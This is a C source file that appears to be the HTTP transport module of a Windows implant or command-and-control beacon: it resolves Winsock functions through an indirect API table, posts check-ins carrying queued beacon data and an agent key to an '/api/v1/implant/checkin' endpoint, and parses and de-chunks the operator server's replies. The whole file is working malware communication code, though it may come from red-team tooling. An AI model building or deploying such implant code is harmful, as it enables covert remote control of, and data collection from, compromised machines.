#include <winsock2.h> /* must precede windows.h (pulled in via implant.h) */
#include <ws2tcpip.h>

#include "http.h"
#include "pic_api.h"
#include "pic_alloc.h"
#include "transport.h"
#include "util.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/*
 * Minimal one-shot HTTP/1.1 client: one connection per check-in, request
 * sent whole, response read with Content-Length honored (or until close).
 *
 * Networking deliberately mirrors the verified one-shot probe (httptest):
 *   - Winsock is initialized ONCE per process (net_wsa_init; a
 *     WSAStartup/WSACleanup pair around every request churns the winsock
 *     state and proved flaky on some VMs' bridged NICs).
 *   - Plain blocking api.connect() with socket send/recv timeouts, instead of
 *     the old FIONBIO + select() connect dance.
 */

/* Finds "Content-Length: <n>" in a header block (case-insensitive). */
static long long header_content_length(const char *head, size_t head_len)
{
    static const char key[] = "content-length:";
    for (size_t i = 0; i + sizeof(key) - 1 <= head_len; i++) {
        size_t j;
        for (j = 0; j < sizeof(key) - 1; j++) {
            char a = head[i + j];
            if (a >= 'A' && a <= 'Z') {
                a = (char)(a - 'A' + 'a');
            }
            if (a != key[j]) {
                break;
            }
        }
        if (j == sizeof(key) - 1) {
            const char *p = head + i + sizeof(key) - 1;
            const char *end = head + head_len;
            while (p < end && (*p == ' ' || *p == '\t')) {
                p++;
            }
            long long n = 0;
            while (p < end && *p >= '0' && *p <= '9') {
                n = n * 10 + (*p++ - '0');
                if (n > IMPLANT_MAX_RESPONSE) {
                    return IMPLANT_MAX_RESPONSE + 1;
                }
            }
            return n;
        }
    }
    return -1;
}

/* True when the header block declares "Transfer-Encoding: chunked"
 * (case-insensitive). Only the transfer-encoding header's value counts;
 * other codings (gzip etc.) are ignored — the server never compresses. */
static int header_is_chunked(const char *head, size_t head_len)
{
    static const char key[] = "transfer-encoding:";
    for (size_t i = 0; i + sizeof(key) - 1 <= head_len; i++) {
        size_t j;
        for (j = 0; j < sizeof(key) - 1; j++) {
            char a = head[i + j];
            if (a >= 'A' && a <= 'Z') {
                a = (char)(a - 'A' + 'a');
            }
            if (a != key[j]) {
                break;
            }
        }
        if (j != sizeof(key) - 1) {
            continue;
        }
        /* Scan this header's value (up to CRLF) for the "chunked" token. */
        const char *p = head + i + sizeof(key) - 1;
        const char *end = head + head_len;
        while (p < end && !(*p == '\r' && p + 1 < end && p[1] == '\n')) {
            if (p + sizeof("chunked") - 1 <= end) {
                int hit = 1;
                for (size_t k = 0; k < sizeof("chunked") - 1; k++) {
                    char a = p[k];
                    if (a >= 'A' && a <= 'Z') {
                        a = (char)(a - 'A' + 'a');
                    }
                    if (a != "chunked"[k]) {
                        hit = 0;
                        break;
                    }
                }
                if (hit) {
                    return 1;
                }
            }
            p++;
        }
    }
    return 0;
}

/*
 * Strips HTTP/1.1 chunked transfer framing from a response body:
 * "<hex-size>[;ext]\r\n<bytes>\r\n" repeated, terminated by a zero-size
 * chunk (any trailers after it are ignored). Returns a NUL-terminated
 * copy (*out_len = decoded length) or NULL on malformed framing. The
 * server pins Content-Length so this only ever fires for a proxy in the
 * middle or a peer that chunks anyway — the framing is then invisible
 * to the wire frame parser otherwise.
 */
static char *dechunk_body(const char *body, size_t body_len, size_t *out_len)
{
    strbuf out;
    sb_init(&out);
    size_t i = 0;
    for (;;) {
        /* Chunk header: hex size, optional ";ext" to end of line, CRLF. */
        long long size = 0;
        int have_digit = 0;
        while (i < body_len) {
            if (body[i] == '\r' && i + 1 < body_len && body[i + 1] == '\n') {
                break;
            }
            if (body[i] == ';') {
                while (i < body_len &&
                       !(body[i] == '\r' && i + 1 < body_len &&
                         body[i + 1] == '\n')) {
                    i++;
                }
                break;
            }
            int v;
            char c = body[i];
            if (c >= '0' && c <= '9') {
                v = c - '0';
            } else if (c >= 'a' && c <= 'f') {
                v = c - 'a' + 10;
            } else if (c >= 'A' && c <= 'F') {
                v = c - 'A' + 10;
            } else {
                sb_free(&out);
                return NULL; /* garbage in the size line */
            }
            if (size > IMPLANT_MAX_RESPONSE) {
                sb_free(&out);
                return NULL;
            }
            size = size * 16 + v;
            have_digit = 1;
            i++;
        }
        if (!have_digit || i + 1 >= body_len) {
            sb_free(&out);
            return NULL; /* truncated size line */
        }
        i += 2; /* skip CRLF */
        if (size == 0) {
            break; /* last chunk; trailers ignored */
        }
        if ((size_t)size > body_len - i) {
            sb_free(&out);
            return NULL; /* chunk runs past the received bytes */
        }
        if (sb_append(&out, body + i, (size_t)size) != 0) {
            sb_free(&out);
            return NULL;
        }
        i += (size_t)size;
        if (i + 1 >= body_len || body[i] != '\r' || body[i + 1] != '\n') {
            sb_free(&out);
            return NULL; /* missing chunk-terminating CRLF */
        }
        i += 2;
    }
    const size_t decoded_len = out.len; /* sb_free zeroes len: read it now */
    char *decoded = (char *)xmalloc(decoded_len + 1);
    if (!decoded) {
        sb_free(&out);
        return NULL;
    }
    if (decoded_len > 0) {
        memcpy(decoded, out.data, decoded_len);
    }
    decoded[decoded_len] = '\0';
    sb_free(&out);
    *out_len = decoded_len;
    return decoded;
}

/* Reads until the response is complete: either Content-Length bytes past the
 * header block, or peer close (when no Content-Length is present). Returns
 * total bytes read, -1 on socket error. (SO_RCVTIMEO is set at socket
 * creation in http_post, bounding each recv below.) */
static long long recv_all(SOCKET s, strbuf *sb)
{
    char      buf[16384];
    long long total = 0;
    long long expected = -1; /* -1 = unknown, 0 = no length (read till close) */
    size_t    sep_scan = 0;  /* bytes of sb already searched for header end */

    for (;;) {
        int n = api.recv(s, buf, sizeof(buf), 0);
        if (n > 0) {
            sb_append(sb, buf, (size_t)n);
            total += n;

            if (expected < 0 && sb->data) {
                /* Look for the header/body separator, then the length. */
                for (size_t i = sep_scan; i + 3 < sb->len; i++) {
                    if (sb->data[i] == '\r' && sb->data[i + 1] == '\n' &&
                        sb->data[i + 2] == '\r' && sb->data[i + 3] == '\n') {
                        long long cl = header_content_length(sb->data, i);
                        expected = cl >= 0 ? (long long)i + 4 + cl : 0;
                        break;
                    }
                }
                sep_scan = sb->len > 3 ? sb->len - 3 : 0;
            }
            if (expected > 0 && total >= expected) {
                break;
            }
            if ((size_t)total > IMPLANT_MAX_RESPONSE) {
                break;
            }
        } else if (n == 0) {
            break; /* orderly shutdown */
        } else {
            int err = api.WSAGetLastError();
            if (err == WSAETIMEDOUT || err == WSAEWOULDBLOCK) {
                break;
            }
            if (err == WSAECONNRESET) {
                break; /* server may close after sending the body */
            }
            return -1;
        }
    }
    return total;
}

/* send() on a blocking socket may transfer fewer bytes than requested
 * (SO_SNDTIMEO expiring mid-transfer is the common case); loop until the
 * whole request is out, resuming after WSAEINTR. Returns 0 on success,
 * -1 on error (the beacon loop retries the whole check-in). */
static int send_all(SOCKET s, const char *data, size_t len)
{
    size_t sent = 0;
    while (sent < len) {
        int n = api.send(s, data + sent, (int)(len - sent), 0);
        if (n < 0) {
            if (api.WSAGetLastError() == WSAEINTR) {
                continue;
            }
            return -1;
        }
        if (n == 0) {
            return -1; /* a blocking send only returns 0 when len == 0 */
        }
        sent += (size_t)n;
    }
    return 0;
}

static int http_post(const implant_config *cfg, const void *body,
                     size_t body_len, const char *agent_key,
                     transport_response *resp)
{
    /* Winsock is up: the beacon loop called the vtable's init() once - but
     * a failed init is not fatal, so re-check the slots before use. */
    if (!net_ws_ok()) {
        debug_log("http: ws2_32 slots unresolved");
        return -1;
    }
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = api.htons((unsigned short)cfg->port);
    api.inet_pton(AF_INET, cfg->host, &addr.sin_addr);

    SOCKET s = api.socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) {
        debug_log("http: socket() failed (err=%d)", api.WSAGetLastError());
        return -1;
    }

    /* Bound connect/send/recv; a stalled handshake surfaces as a WSA error
     * instead of hanging the beacon loop forever. */
    DWORD timeout = IMPLANT_NET_TIMEOUT;
    api.setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (const char *)&timeout, sizeof(timeout));
    api.setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout, sizeof(timeout));

    int rc = -1;
    debug_log("http: connecting to %s:%d ...", cfg->host, cfg->port);
    if (api.connect(s, (struct sockaddr *)&addr, sizeof(addr)) == 0) {
        debug_log("http: connected");
        /* Build the request. */
        strbuf req;
        sb_init(&req);
        sb_appendf(&req,
                   "POST /api/v1/implant/checkin HTTP/1.1\r\n"
                   "Host: %s:%d\r\n"
                   "X-Agent-Key: %s\r\n"
                   "Content-Type: application/octet-stream\r\n"
                   "Content-Length: %zu\r\n"
                   "Connection: close\r\n"
                   "\r\n",
                   cfg->host, cfg->port, agent_key, body_len);
        sb_append(&req, body, body_len);

        transport_response out = {0, NULL, 0};
        if (send_all(s, req.data, req.len) == 0) {
            debug_log("http: request sent (%lu bytes, body %lu bytes)",
                      (unsigned long)req.len, (unsigned long)body_len);
            strbuf raw;
            sb_init(&raw);
            long long got = recv_all(s, &raw);
            if (got < 0) {
                debug_log("http: recv failed (err=%d)", api.WSAGetLastError());
            } else if (got == 0) {
                debug_log("http: connection closed with no response");
            } else {
                debug_log("http: response received (%lld bytes)", got);
                /* Split headers from body. */
                char *sep = NULL;
                for (size_t i = 0; i + 3 < raw.len; i++) {
                    if (raw.data[i] == '\r' && raw.data[i + 1] == '\n' &&
                        raw.data[i + 2] == '\r' && raw.data[i + 3] == '\n') {
                        sep = raw.data + i + 4;
                        break;
                    }
                }
                if (sep) {
                    size_t head_len = (size_t)(sep - raw.data - 4);
                    /* "HTTP/1.1 <status> ..." */
                    out.status = 0;
                    if (head_len > 12 && strncmp(raw.data, "HTTP/", 5) == 0) {
                        out.status = atoi(raw.data + 9);
                    }
                    size_t wire_body_len = raw.len - (size_t)(sep - raw.data);
                    const char *wire_body = sep;
                    char *decoded = NULL;
                    /* Chunked framing (a proxy in the middle, or a peer
                     * that chunks anyway — recv_all read till close since
                     * no Content-Length was pinned): strip it so the body
                     * is the bare frame. */
                    if (header_is_chunked(raw.data, head_len)) {
                        size_t decoded_len = 0;
                        decoded = dechunk_body(wire_body, wire_body_len,
                                               &decoded_len);
                        if (!decoded) {
                            debug_log("http: malformed chunked body "
                                      "(%lu bytes)",
                                      (unsigned long)wire_body_len);
                        } else {
                            wire_body = decoded;
                            wire_body_len = decoded_len;
                        }
                    }
                    if (decoded || wire_body_len <= IMPLANT_MAX_RESPONSE) {
                        out.body = xmalloc(wire_body_len + 1);
                        if (out.body) {
                            memcpy(out.body, wire_body, wire_body_len);
                            out.body[wire_body_len] = '\0';
                            out.body_len = wire_body_len;
                            debug_log("http: status %d, body %lu bytes",
                                      out.status,
                                      (unsigned long)wire_body_len);
                            rc = 0;
                        } else {
                            debug_log("http: out of memory for response "
                                      "body");
                        }
                    }
                    xfree(decoded);
                } else {
                    debug_log("http: response has no header/body separator");
                }
            }
            sb_free(&raw);
        } else {
            debug_log("http: send failed (err=%d)", api.WSAGetLastError());
        }
        sb_free(&req);
        *resp = out;
    } else {
        debug_log("http: connect to %s:%d failed (err=%d)", cfg->host,
                  cfg->port, api.WSAGetLastError());
    }

    api.closesocket(s);
    return rc;
}

static void http_free_response(transport_response *resp)
{
    if (resp) {
        xfree(resp->body);
        resp->body = NULL;
        resp->body_len = 0;
        resp->status = 0;
    }
}

/* Unlimited: HTTP check-ins carry whatever the beacon queue holds (the
 * server truncates oversized streams on ingest). */
static size_t http_request_limit(void)
{
    return 0;
}

const implant_transport transport_http = {
    .name            = "http",
    .init            = net_wsa_init,
    .post            = http_post,
    .free_response   = http_free_response,
    .request_limit   = http_request_limit,
};